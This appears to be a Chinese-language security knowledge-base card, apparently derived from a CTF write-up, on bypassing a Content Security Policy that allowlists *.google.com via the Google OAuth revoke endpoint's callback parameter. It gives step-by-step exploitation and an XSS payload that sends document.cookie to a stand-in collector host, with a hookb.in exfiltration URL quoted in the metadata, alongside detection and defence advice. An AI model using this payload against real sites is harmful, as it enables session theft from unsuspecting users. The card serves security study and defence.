---
id: web-generic-xss-csp-allowlist-google-oauth-revoke-jsonp-callback
title: CSP allowlist 放行 *.google.com 的绕过：借 accounts.google.com OAuth revoke 接口的 callback 参数反射执行任意 JS
type: scenario
domain: web
path: web/generic/xss
technique: csp-allowlist-google-oauth-revoke-callback-jsonp
tags:
- xss
- csp
- csp-bypass
- allowlist
- jsonp
- callback
- google-oauth
- script-src
- cookie-theft
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V936
  verified_at: '2026-11-17T23:55:22+08:00'
  notes: 已对照原文与图片核对：图 11 题目 CSP 为 default-src 'self'; script-src 'self' *.google.com; connect-src *，原文用 accounts.google.com/o/oauth2/revoke?callback=window.location.href='https://hookb.in/...?'+document.cookie 的 script 注入实现外带，与卡片 payload 一致；无该接口执行成功截图，依赖 Google 历史 callback 回显行为，confidence 保留 medium 合理。与同源 JSONP 卡（self）非同一条链，dedup_review 理由成立。未实测该第三方接口现状。
url: /docs/web/generic/xss/web-generic-xss-csp-allowlist-google-oauth-revoke-jsonp-callback/
draft: false
kb_aliases:
- CSP 白名单 *.google.com 绕过
- accounts.google.com/o/oauth2/revoke callback
- Google OAuth JSONP gadget
- 白名单域 callback 反射
- script-src 通配子域绕过
---

## 一句话结论

当 CSP 的 `script-src` 允许 `*.google.com`（或 `https://accounts.google.com`）时，白名单域上的 `https://accounts.google.com/o/oauth2/revoke?callback=<正文>` 会把 callback 参数直接拼进 JavaScript 响应，攻击者只需在 HTML 注入点放入 `<script src=该接口?callback=任意表达式>`，浏览器就按白名单加载并执行这段响应，callback 表达式可读取目标页面的 document.cookie 并拼进 location 完成外带，绕过 CSP。

## 原理

- **CSP 信任的是脚本来源，不是脚本内容**：`script-src 'self' *.google.com` 表示凡是从 google.com 任意子域加载的脚本都允许执行；即使页面禁止内联脚本，白名单域返回的 JS 也会被当作合法脚本执行。
- **白名单域上的 callback/JSONP 端点成为执行原语**：`accounts.google.com/o/oauth2/revoke` 在历史上支持 `callback` 参数，并把参数值写入 JavaScript 响应（形如 `callback(...);` 的回调包装）。参数值未做“只能是合法标识符”的严格限制时，攻击者可以直接放入任意 JavaScript 表达式。
- **为什么能读到目标站数据**：脚本标签跨域加载不受同源策略限制，脚本代码在包含它的页面（目标站）的上下文中执行，因此 `document.cookie`、页面 DOM、CSRF token 都属于目标站；CSP 又因来源在白名单内而不拦截。攻击者把表达式写成 `window.location.href='https://collector/?'+document.cookie` 即可把数据带出。
- **与同源 JSONP 的区别**：本场景不需要目标站自身提供 JSONP 端点，而是利用被 CSP 放行的第三方大域（Google）上的历史回调接口；通配子域白名单（`*.google.com`）显著扩大了这类 gadget 的搜索面。
- **根因**：CSP 允许列表过宽（通配整个第三方域），同时该域存在把用户输入拼进 JS 响应的接口；两者叠加把“第三方脚本源”变成“攻击者可控脚本源”。

## 触发条件

- CSP `script-src` 包含 `*.google.com`、`https://accounts.google.com` 或更宽的通配第三方域，且页面存在 HTML 注入点（能插入 `<script src=...>`）。
- 白名单域上存在 callback 参数反射进 JavaScript 响应的接口（原文为 Google OAuth revoke 的 callback）；接口无需认证、未限制 callback 字符集。
- 目标页面的敏感数据可在脚本上下文读取（document.cookie 非 HttpOnly 等）。
- 浏览器对跨域脚本加载不施加同源限制，CSP 未使用 nonce/hash/strict-dynamic 收紧策略。

## 利用步骤

1. 读取目标响应头，确认 `script-src` 的白名单包含 `*.google.com` 等通配第三方域，并确认内联脚本被禁止。
2. 寻找注入点：留言、昵称、搜索参数等能把 `<script src=...>` 插入页面的位置。
3. 验证白名单接口：请求 `https://accounts.google.com/o/oauth2/revoke?callback=alert(1)`，确认响应为可执行的 JS 且 callback 值被原样写入。
4. 构造注入 payload：`"><script src="https://accounts.google.com/o/oauth2/revoke?callback=window.location.href='https://collector/?'+document.cookie;"></script>`，通过注入点提交。
5. 受害者访问页面，浏览器从白名单域加载脚本并执行表达式，跳转请求把 cookie 带到收集端；查看收集端日志确认。

## PoC

目标 CSP（示例）：

```text
Content-Security-Policy: default-src 'self'; script-src 'self' *.google.com; connect-src *
```

注入 payload（HTML 上下文，先闭合原属性/标签再插入 script）：

```html
"><script src="https://accounts.google.com/o/oauth2/revoke?callback=window.location.href='https://collector.example/?'+document.cookie;"></script>
```

若响应包装为 `callbackValue(...)` 形式，也可用 `callback=alert(1)//` 之类先验证可执行性。原文利用该 payload 让受害者浏览器跳转到 hookb.in 并携带 document.cookie，从而拿到 flag。

## 变体与关联

- 变体：其他放行 `*.google.com`/Google API 域的应用可复用同类回调/JSONP 接口；任何被 CSP 放行的第三方大域若存在 callback 反射（旧 API、JSONP 文档接口、OAuth 回调包装）都可作为 gadget。
- 变体：`connect-src *` 之类的宽松配置还可让脚本直接把数据 fetch 出去，不必依赖跳转。
- 关联：[[web-generic-xss-csp-self-jsonp-callback-bypass]]（同源 JSONP 回调绕过，机制相同但来源为 self）、[[web-generic-xss-csp-allowlist-paypalobjects-jquery-youtube-gadget]]（白名单域上的 DOM XSS gadget）、[[web-generic-xss-csp-static-nonce-reuse-injected-script]]（nonce 策略被静态复用破坏）。
- 环境差异：第三方接口的回调行为可能随服务方调整而失效，利用前需实测响应形态；`strict-dynamic`、nonce/hash 与 SRI 会改变可利用性。

## 检测与防御

- 防御：不要用通配整个第三方大域作为 script-src 白名单；只放行确实需要且可控的精确脚本 URL，优先 nonce/hash + `strict-dynamic`；移除未使用的白名单域；对注入点做 HTML 转义；cookie 加 HttpOnly/SameSite；开启 CSP report 监控。
- 检测：审计 CSP 中的 `*.google.com` 等宽通配；在代理日志中搜索 `script-src` 白名单域加 `callback=` 的异常 URL；检测页面请求中带外部 callback 的可疑脚本加载与外带跳转。
- 注意：第三方回调接口属于对方资产，验证应使用自己的靶场或在授权范围内进行，不要对真实用户发起数据外带。
